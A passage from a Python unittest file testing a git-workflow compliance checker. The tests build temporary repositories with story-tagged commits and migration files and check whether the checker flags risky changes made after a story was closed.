                        repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                        repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {"NOTES.md": "closed again\n"})
                        if pull_request:
                            repo.git("push", "-q", "origin", "later")
                            repo.git("checkout", "-q", "main")
                            clone = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=number)
                            self.assertIn("RISKY_AFTER_CLOSE", self.errors(clone, "--ci", env=PR_ENV))
                        else:
                            repo.publish()
                            self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))

    def test_HARN_022_S1_breaker28_two_concurrent_closes_after_a_decided_head_keep_their_common_cover_ESC_408(self):
        x = story("X-001", touches=(self.MIG,))
        repo, _ = self.new(files={path_of("X-001"): x})
        repo.git("checkout", "-q", "-b", "x")
        h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
        rounds = "\n## Breaker rounds\n" + "".join(round_line(k, h, f"1 finding: ESC-{k} · fixed after") for k in (1, 2, 3))
        repo.commit("fix: round 3 finding\n\nPart-of: X-001",
                    {self.MIG: "create table a(id int);\n", path_of("X-001"): x + rounds + self.DEC})
        repo.git("checkout", "-q", "-b", "y")
        repo.commit("feat: X (one delivery)\n\nDone.\n\nStory: X-001", {"NOTES.md": "closed by y\n"})
        repo.git("checkout", "-q", "x")
        repo.commit("feat: X (another delivery)\n\nDone.\n\nStory: X-001", {"NOTES2.md": "closed by x\n"})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge x", "x", when=repo.next_date())
        repo.git("merge", "-q", "--no-ff", "-m", "Merge y", "y", when=repo.next_date())
        repo.publish()
        self.assertEqual(self.errors(repo, "--ci"), [])


if __name__ == "__main__":
    unittest.main()
